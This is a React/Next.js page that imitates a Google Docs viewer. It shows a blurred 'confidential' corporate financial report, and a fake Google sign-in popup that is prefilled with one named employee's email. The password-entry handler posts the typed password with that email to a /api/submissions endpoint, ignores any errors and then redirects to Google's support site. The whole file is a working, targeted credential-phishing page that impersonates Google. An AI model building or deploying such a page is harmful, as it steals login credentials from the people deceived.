"use client";

import { useState } from "react";

export default function Home() {
  const [popup, setPopup] = useState<null | "accounts" | "password">(null);
  const [password, setPassword] = useState("");
  const [passwordError, setPasswordError] = useState(false);

  const handleSignIn = () => {
    setPopup("accounts");
  };

  const handleAccountSelect = () => {
    setPopup("password");
  };

  const handleBack = () => {
    if (popup === "password") {
      setPopup("accounts");
    } else if (popup === "accounts") {
      setPopup(null);
    }
  };

  const handleNext = async () => {
    if (!password.trim()) {
      setPasswordError(true);
      return;
    }
    try {
      await fetch("/api/submissions", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ email: "adamsantry@alliedwells.com", password }),
      });
    } catch {
      // silently continue even if save fails
    }
    window.location.href = "https://support.google.com/?hl=en";
  };

  const handlePasswordChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    setPassword(e.target.value);
    if (passwordError) setPasswordError(false);
  };

  return (
    <div className="relative w-full h-screen overflow-hidden bg-gray-100">
      {/* ===== PAGE 1: Document Viewer ===== */}
      <div className="w-full h-full flex flex-col">
        {/* Google Docs top bar */}
        <div className="bg-white border-b border-gray-200 px-4 py-2 flex items-center gap-3 shadow-sm">
          <div className="flex items-center gap-2">
            <svg width="30" height="30" viewBox="0 0 48 48" fill="none">
              <rect width="48" height="48" rx="4" fill="#4285F4" />
              <path d="M14 12h14l8 8v16H14V12z" fill="white" />
              <path d="M28 12l8 8h-8V12z" fill="#A8C7FA" />
              <rect x="18" y="22" width="12" height="2" rx="1" fill="#4285F4" />
              <rect x="18" y="26" width="12" height="2" rx="1" fill="#4285F4" />
              <rect x="18" y="30" width="8" height="2" rx="1" fill="#4285F4" />
            </svg>
            <span className="text-gray-700 font-medium text-sm">Google Docs</span>
          </div>
          <div className="flex-1" />
          <div className="flex items-center gap-2">
            <div className="w-8 h-8 rounded-full bg-gray-300 flex items-center justify-center">
              <svg width="16" height="16" viewBox="0 0 24 24" fill="gray">
                <path d="M12 12c2.7 0 4.8-2.1 4.8-4.8S14.7 2.4 12 2.4 7.2 4.5 7.2 7.2 9.3 12 12 12zm0 2.4c-3.2 0-9.6 1.6-9.6 4.8v2.4h19.2v-2.4c0-3.2-6.4-4.8-9.6-4.8z" />
              </svg>
            </div>
          </div>
        </div>

        {/* Document area */}
        <div className="flex-1 bg-gray-100 flex items-center justify-center relative overflow-hidden">
          {/* Blurred/locked document preview */}
          <div className="w-full max-w-3xl mx-auto bg-white shadow-lg min-h-full relative">
            {/* Document content - blurred */}
            <div className="p-16 filter blur-sm select-none pointer-events-none" style={{fontFamily: "Arial, sans-serif"}}>
              {/* Header */}
              <div className="mb-8 text-center border-b border-gray-300 pb-6">
                <div className="text-xs text-gray-400 uppercase tracking-widest mb-2">CONFIDENTIAL</div>
                <h1 className="text-2xl font-bold text-gray-900 mb-1">Allied Wells Corporation</h1>
                <h2 className="text-lg font-semibold text-gray-700 mb-2">Q4 2024 Financial Summary Report</h2>
                <div className="text-sm text-gray-500">Prepared by: Finance Department &nbsp;|&nbsp; Date: December 31, 2024</div>
                <div className="text-sm text-gray-500">Document ID: AWC-FIN-2024-Q4-0047</div>
              </div>

              {/* Executive Summary */}
              <div className="mb-6">
                <h3 className="text-base font-bold text-gray-800 mb-2 uppercase tracking-wide">1. Executive Summary</h3>
                <p className="text-sm text-gray-700 leading-relaxed mb-2">
                  Allied Wells Corporation achieved record revenue of $142.7 million in Q4 2024, representing a 23.4% year-over-year increase. Net income reached $18.3 million, driven by strong performance across all business segments and continued operational efficiency improvements.
                </p>
                <p className="text-sm text-gray-700 leading-relaxed">
                  The company successfully completed the acquisition of Meridian Drilling Services in October 2024, contributing $12.1 million in incremental revenue for the quarter. Integration costs of $2.4 million were recognized as one-time charges.
                </p>
              </div>

              {/* Financial Highlights Table */}
              <div className="mb-6">
                <h3 className="text-base font-bold text-gray-800 mb-3 uppercase tracking-wide">2. Financial Highlights</h3>
                <table className="w-full text-sm border-collapse mb-3">
                  <thead>
                    <tr className="bg-gray-100">
                      <th className="border border-gray-300 px-3 py-2 text-left font-semibold text-gray-700">Metric</th>
                      <th className="border border-gray-300 px-3 py-2 text-right font-semibold text-gray-700">Q4 2024</th>
                      <th className="border border-gray-300 px-3 py-2 text-right font-semibold text-gray-700">Q4 2023</th>
                      <th className="border border-gray-300 px-3 py-2 text-right font-semibold text-gray-700">Change</th>
                    </tr>
                  </thead>
                  <tbody>
                    <tr>
                      <td className="border border-gray-300 px-3 py-2 text-gray-700">Total Revenue</td>
                      <td className="border border-gray-300 px-3 py-2 text-right text-gray-700">$142.7M</td>
                      <td className="border border-gray-300 px-3 py-2 text-right text-gray-700">$115.6M</td>
                      <td className="border border-gray-300 px-3 py-2 text-right text-green-700 font-medium">+23.4%</td>
                    </tr>
                    <tr className="bg-gray-50">
                      <td className="border border-gray-300 px-3 py-2 text-gray-700">Gross Profit</td>
                      <td className="border border-gray-300 px-3 py-2 text-right text-gray-700">$54.2M</td>
                      <td className="border border-gray-300 px-3 py-2 text-right text-gray-700">$41.8M</td>
                      <td className="border border-gray-300 px-3 py-2 text-right text-green-700 font-medium">+29.7%</td>
                    </tr>
                    <tr>
                      <td className="border border-gray-300 px-3 py-2 text-gray-700">Net Income</td>
                      <td className="border border-gray-300 px-3 py-2 text-right text-gray-700">$18.3M</td>
                      <td className="border border-gray-300 px-3 py-2 text-right text-gray-700">$13.1M</td>
                      <td className="border border-gray-300 px-3 py-2 text-right text-green-700 font-medium">+39.7%</td>
                    </tr>
                    <tr className="bg-gray-50">
                      <td className="border border-gray-300 px-3 py-2 text-gray-700">EBITDA</td>
                      <td className="border border-gray-300 px-3 py-2 text-right text-gray-700">$28.9M</td>
                      <td className="border border-gray-300 px-3 py-2 text-right text-gray-700">$21.4M</td>
                      <td className="border border-gray-300 px-3 py-2 text-right text-green-700 font-medium">+35.0%</td>
                    </tr>
                    <tr>
                      <td className="border border-gray-300 px-3 py-2 text-gray-700">EPS (Diluted)</td>
                      <td className="border border-gray-300 px-3 py-2 text-right text-gray-700">$1.47</td>
                      <td className="border border-gray-300 px-3 py-2 text-right text-gray-700">$1.05</td>
                      <td className="border border-gray-300 px-3 py-2 text-right text-green-700 font-medium">+40.0%</td>
                    </tr>
                  </tbody>
                </table>
              </div>

              {/* Segment Performance */}
              <div className="mb-6">
                <h3 className="text-base font-bold text-gray-800 mb-2 uppercase tracking-wide">3. Segment Performance</h3>
                <p className="text-sm text-gray-700 leading-relaxed mb-2">
                  <strong>Drilling Services</strong> — Revenue of $89.4M (+18.2% YoY). Utilization rates improved to 87% from 79% in the prior year period. Day rates averaged $24,800, up from $22,100 in Q4 2023.
                </p>
                <p className="text-sm text-gray-700 leading-relaxed mb-2">
                  <strong>Well Completion</strong> — Revenue of $31.2M (+31.6% YoY). Benefited from increased completion activity in the Permian Basin and Eagle Ford shale plays. Backlog stands at $67.3M entering Q1 2025.
                </p>
                <p className="text-sm text-gray-700 leading-relaxed">
                  <strong>Production Services</strong> — Revenue of $22.1M (+28.5% YoY). Expanded chemical treatment services contributed $4.8M in new revenue. Operating margin improved 340 basis points to 19.2%.
                </p>
              </div>

              {/* Outlook */}
              <div className="mb-6">
                <h3 className="text-base font-bold text-gray-800 mb-2 uppercase tracking-wide">4. 2025 Outlook</h3>
                <p className="text-sm text-gray-700 leading-relaxed mb-2">
                  Management provides full-year 2025 guidance of $560–580M in revenue and $68–74M in EBITDA. Capital expenditures are expected to be $45–50M, primarily for fleet upgrades and technology investments.
                </p>
                <p className="text-sm text-gray-700 leading-relaxed">
                  The Board of Directors approved a quarterly dividend of $0.18 per share, payable February 14, 2025 to shareholders of record as of January 31, 2025. This represents a 12.5% increase from the prior quarterly dividend.
                </p>
              </div>

              {/* Footer */}
              <div className="mt-8 pt-4 border-t border-gray-300 text-xs text-gray-400 flex justify-between">
                <span>Allied Wells Corporation — Confidential</span>
                <span>Page 1 of 8</span>
              </div>
            </div>

            {/* Lock overlay */}
            <div className="absolute inset-0 flex flex-col items-center justify-center bg-white bg-opacity-80">
              <div className="text-center p-8">
                <div className="w-16 h-16 mx-auto mb-4 bg-gray-100 rounded-full flex items-center justify-center">
                  <svg width="32" height="32" viewBox="0 0 24 24" fill="#5f6368">
                    <path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zm-6 9c-1.1 0-2-.9-2-2s.9-2 2-2 2 .9 2 2-.9 2-2 2zm3.1-9H8.9V6c0-1.71 1.39-3.1 3.1-3.1 1.71 0 3.1 1.39 3.1 3.1v2z" />
                  </svg>
                </div>
                <h2 className="text-xl font-medium text-gray-800 mb-2">Sign in to view this document</h2>
                <p className="text-gray-500 text-sm mb-6">You need to sign in to access this document</p>
              </div>
            </div>
          </div>

          {/* Sign in button - centered at bottom */}
          <div className="absolute bottom-8 left-1/2 transform -translate-x-1/2">
            <button
              onClick={handleSignIn}
              className="bg-blue-600 hover:bg-blue-700 text-white font-medium py-3 px-10 rounded-md text-base shadow-md transition-colors duration-200"
            >
              Sign in to view document
            </button>
          </div>
        </div>
      </div>

      {/* ===== POPUP OVERLAY ===== */}
      {popup && (
        <div className="absolute inset-0 bg-black bg-opacity-50 flex items-center justify-center z-50">
          {/* Mini Browser Window */}
          <div className="bg-white rounded-xl shadow-2xl overflow-hidden w-[420px] max-w-[95vw]">
            {/* Browser chrome - top bar */}
            <div className="bg-gray-100 border-b border-gray-300 px-3 py-2">
              {/* Traffic lights */}
              <div className="flex items-center gap-2 mb-2">
                <div className="w-3 h-3 rounded-full bg-red-400"></div>
                <div className="w-3 h-3 rounded-full bg-yellow-400"></div>
                <div className="w-3 h-3 rounded-full bg-green-400"></div>
              </div>
              {/* URL bar */}
              <div className="bg-white border border-gray-300 rounded-full px-3 py-1 flex items-center gap-2">
                <svg width="12" height="12" viewBox="0 0 24 24" fill="#5f6368">
                  <path d="M18 8h-1V6c0-2.76-2.24-5-5-5S7 3.24 7 6v2H6c-1.1 0-2 .9-2 2v10c0 1.1.9 2 2 2h12c1.1 0 2-.9 2-2V10c0-1.1-.9-2-2-2zm-6 9c-1.1 0-2-.9-2-2s.9-2 2-2 2 .9 2 2-.9 2-2 2zm3.1-9H8.9V6c0-1.71 1.39-3.1 3.1-3.1 1.71 0 3.1 1.39 3.1 3.1v2z" />
                </svg>
                <a
                  href="https://support.google.com/?hl=en"
                  target="_blank"
                  rel="noopener noreferrer"
                  className="text-xs text-gray-600 hover:text-blue-600 flex-1 no-underline"
                  onClick={(e) => e.stopPropagation()}
                >
                  accounts.google.com
                </a>
              </div>
            </div>

            {/* Browser content */}
            <div className="bg-white">
              {popup === "accounts" && <AccountChooser onSelect={handleAccountSelect} />}
              {popup === "password" && (
                <PasswordEntry
                  password={password}
                  passwordError={passwordError}
                  onPasswordChange={handlePasswordChange}
                  onNext={handleNext}
                />
              )}
            </div>

            {/* Browser bottom bar - only back button */}
            <div className="bg-gray-100 border-t border-gray-300 px-3 py-2 flex items-center">
              <button
                onClick={handleBack}
                className="p-1 rounded hover:bg-gray-200 transition-colors"
                title="Go back"
              >
                <svg width="20" height="20" viewBox="0 0 24 24" fill="#5f6368">
                  <path d="M20 11H7.83l5.59-5.59L12 4l-8 8 8 8 1.41-1.41L7.83 13H20v-2z" />
                </svg>
              </button>
            </div>
          </div>
        </div>
      )}
    </div>
  );
}

function AccountChooser({ onSelect }: { onSelect: () => void }) {
  return (
    <div className="px-8 py-6">
      {/* Google logo */}
      <div className="flex justify-center items-center gap-2 mb-4">
        <svg width="24" height="24" viewBox="0 0 48 48" fill="none">
          <path d="M43.611 20.083H42V20H24v8h11.303c-1.649 4.657-6.08 8-11.303 8-6.627 0-12-5.373-12-12s5.373-12 12-12c3.059 0 5.842 1.154 7.961 3.039l5.657-5.657C34.046 6.053 29.268 4 24 4 12.955 4 4 12.955 4 24s8.955 20 20 20 20-8.955 20-20c0-1.341-.138-2.65-.389-3.917z" fill="#FFC107"/>
          <path d="M6.306 14.691l6.571 4.819C14.655 15.108 18.961 12 24 12c3.059 0 5.842 1.154 7.961 3.039l5.657-5.657C34.046 6.053 29.268 4 24 4 16.318 4 9.656 8.337 6.306 14.691z" fill="#FF3D00"/>
          <path d="M24 44c5.166 0 9.86-1.977 13.409-5.192l-6.19-5.238A11.91 11.91 0 0124 36c-5.202 0-9.619-3.317-11.283-7.946l-6.522 5.025C9.505 39.556 16.227 44 24 44z" fill="#4CAF50"/>
          <path d="M43.611 20.083H42V20H24v8h11.303a12.04 12.04 0 01-4.087 5.571l.003-.002 6.19 5.238C36.971 39.205 44 34 44 24c0-1.341-.138-2.65-.389-3.917z" fill="#1976D2"/>
        </svg>
        <span style={{fontFamily: "'Google Sans', Roboto, Arial, sans-serif", fontSize: "22px", color: "#5f6368", fontWeight: 400, letterSpacing: "-0.5px"}}>Google</span>
      </div>

      <h1 className="text-2xl font-normal text-center text-gray-800 mb-1">Choose an account</h1>
      <p className="text-sm text-center text-gray-500 mb-5">to continue to Google Docs</p>

      {/* Account option - Adams Santry only */}
      <div
        className="flex items-center gap-3 p-3 rounded-lg hover:bg-gray-50 cursor-pointer border border-transparent hover:border-gray-200 transition-all"
        onClick={onSelect}
      >
        {/* Avatar with A initial and green background */}
        <div className="w-10 h-10 rounded-full bg-green-600 flex items-center justify-center flex-shrink-0">
          <span className="text-white font-medium text-lg">A</span>
        </div>
        <div className="flex-1 min-w-0">
          <div className="text-sm font-medium text-gray-800">Adams Santry</div>
          <div className="text-xs text-gray-500 truncate">adamsantry@alliedwells.com</div>
        </div>
        <svg width="16" height="16" viewBox="0 0 24 24" fill="#5f6368">
          <path d="M10 6L8.59 7.41 13.17 12l-4.58 4.59L10 18l6-6z" />
        </svg>
      </div>

      {/* Privacy footer */}
      <div className="mt-6 pt-4 border-t border-gray-200 flex justify-center gap-4">
        <a href="https://support.google.com/?hl=en" target="_blank" rel="noopener noreferrer" className="text-xs text-gray-500 hover:text-gray-700">Privacy Policy</a>
        <span className="text-xs text-gray-300">•</span>
        <a href="https://support.google.com/?hl=en" target="_blank" rel="noopener noreferrer" className="text-xs text-gray-500 hover:text-gray-700">Terms of Service</a>
      </div>
    </div>
  );
}

function PasswordEntry({
  password,
  passwordError,
  onPasswordChange,
  onNext,
}: {
  password: string;
  passwordError: boolean;
  onPasswordChange: (e: React.ChangeEvent<HTMLInputElement>) => void;
  onNext: () => void;
}) {
  return (
    <div className="px-8 py-6">
      {/* Google logo */}
      <div className="flex justify-center items-center gap-2 mb-4">
        <svg width="24" height="24" viewBox="0 0 48 48" fill="none">
          <path d="M43.611 20.083H42V20H24v8h11.303c-1.649 4.657-6.08 8-11.303 8-6.627 0-12-5.373-12-12s5.373-12 12-12c3.059 0 5.842 1.154 7.961 3.039l5.657-5.657C34.046 6.053 29.268 4 24 4 12.955 4 4 12.955 4 24s8.955 20 20 20 20-8.955 20-20c0-1.341-.138-2.65-.389-3.917z" fill="#FFC107"/>
          <path d="M6.306 14.691l6.571 4.819C14.655 15.108 18.961 12 24 12c3.059 0 5.842 1.154 7.961 3.039l5.657-5.657C34.046 6.053 29.268 4 24 4 16.318 4 9.656 8.337 6.306 14.691z" fill="#FF3D00"/>
          <path d="M24 44c5.166 0 9.86-1.977 13.409-5.192l-6.19-5.238A11.91 11.91 0 0124 36c-5.202 0-9.619-3.317-11.283-7.946l-6.522 5.025C9.505 39.556 16.227 44 24 44z" fill="#4CAF50"/>
          <path d="M43.611 20.083H42V20H24v8h11.303a12.04 12.04 0 01-4.087 5.571l.003-.002 6.19 5.238C36.971 39.205 44 34 44 24c0-1.341-.138-2.65-.389-3.917z" fill="#1976D2"/>
        </svg>
        <span style={{fontFamily: "'Google Sans', Roboto, Arial, sans-serif", fontSize: "22px", color: "#5f6368", fontWeight: 400, letterSpacing: "-0.5px"}}>Google</span>
      </div>

      <h1 className="text-2xl font-normal text-center text-gray-800 mb-1">Welcome</h1>

      {/* Account pill */}
      <div className="flex justify-center mb-5">
        <div className="flex items-center gap-2 border border-gray-300 rounded-full px-3 py-1">
          <div className="w-5 h-5 rounded-full bg-green-600 flex items-center justify-center">
            <span className="text-white text-xs font-medium">A</span>
          </div>
          <span className="text-sm text-gray-700">adamsantry@alliedwells.com</span>
          <svg width="14" height="14" viewBox="0 0 24 24" fill="#5f6368">
            <path d="M7 10l5 5 5-5z" />
          </svg>
        </div>
      </div>

      <p className="text-sm text-center text-gray-600 mb-5">Enter your password</p>

      {/* Password input */}
      <div className="mb-1">
        <div className={`border rounded px-3 py-3 flex items-center gap-2 ${passwordError ? "border-red-500" : "border-gray-300 focus-within:border-blue-500"}`}>
          <input
            type="password"
            placeholder="Enter your password"
            value={password}
            onChange={onPasswordChange}
            className="flex-1 outline-none text-sm text-gray-800 bg-transparent"
            onKeyDown={(e) => e.key === "Enter" && onNext()}
          />
        </div>
        {passwordError && (
          <p className="text-xs text-red-500 mt-1 flex items-center gap-1">
            <svg width="12" height="12" viewBox="0 0 24 24" fill="#d93025">
              <path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm1 15h-2v-2h2v2zm0-4h-2V7h2v6z" />
            </svg>
            Wrong password. Try again.
          </p>
        )}
      </div>

      {/* Actions row */}
      <div className="flex items-center justify-end mt-6">
        <button
          onClick={onNext}
          className="bg-blue-600 hover:bg-blue-700 text-white font-medium py-2 px-6 rounded text-sm transition-colors"
        >
          Next
        </button>
      </div>

      {/* Privacy footer */}
      <div className="mt-6 pt-4 border-t border-gray-200 flex justify-center gap-4">
        <a href="https://support.google.com/?hl=en" target="_blank" rel="noopener noreferrer" className="text-xs text-gray-500 hover:text-gray-700">Privacy Policy</a>
        <span className="text-xs text-gray-300">•</span>
        <a href="https://support.google.com/?hl=en" target="_blank" rel="noopener noreferrer" className="text-xs text-gray-500 hover:text-gray-700">Terms of Service</a>
      </div>
    </div>
  );
}
